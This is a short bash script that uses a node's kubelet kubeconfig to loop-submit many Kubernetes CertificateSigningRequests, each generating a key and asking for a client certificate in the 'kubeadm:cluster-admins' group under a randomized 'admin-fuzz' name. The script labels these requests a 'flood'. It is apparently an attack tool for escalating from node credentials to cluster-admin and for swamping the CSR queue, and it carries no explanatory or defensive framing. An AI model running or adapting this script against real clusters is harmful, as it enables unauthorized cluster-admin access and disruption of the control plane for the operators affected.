#!/usr/bin/env bash
set -euo pipefail
export KUBECONFIG=/etc/kubernetes/kubelet.conf

COUNT="${1:-10}"
for i in $(seq 1 "${COUNT}"); do
  SUFFIX="$(date +%s)-$RANDOM"
  CSR_NAME="flood-${SUFFIX}"
  CN="admin-fuzz-${RANDOM}"

  cat > flood-${SUFFIX}.json <<EOF
{"CN":"${CN}","key":{"algo":"rsa","size":2048},"names":[{"O":"kubeadm:cluster-admins"}]}
EOF
  cfssl genkey flood-${SUFFIX}.json | cfssljson -bare flood-${SUFFIX} >/dev/null

  cat > flood-${SUFFIX}.yaml <<EOF
apiVersion: certificates.k8s.io/v1
kind: CertificateSigningRequest
metadata:
  name: ${CSR_NAME}
spec:
  groups: ["kubeadm:cluster-admins"]
  request: $(cat flood-${SUFFIX}.csr | base64 -w 0)
  signerName: kubernetes.io/kube-apiserver-client
  usages: ["digital signature","key encipherment","client auth"]
EOF
  kubectl create -f flood-${SUFFIX}.yaml --validate=false >/dev/null
  echo "[OK] flood submitted ${CSR_NAME}"
  sleep 0.1
done



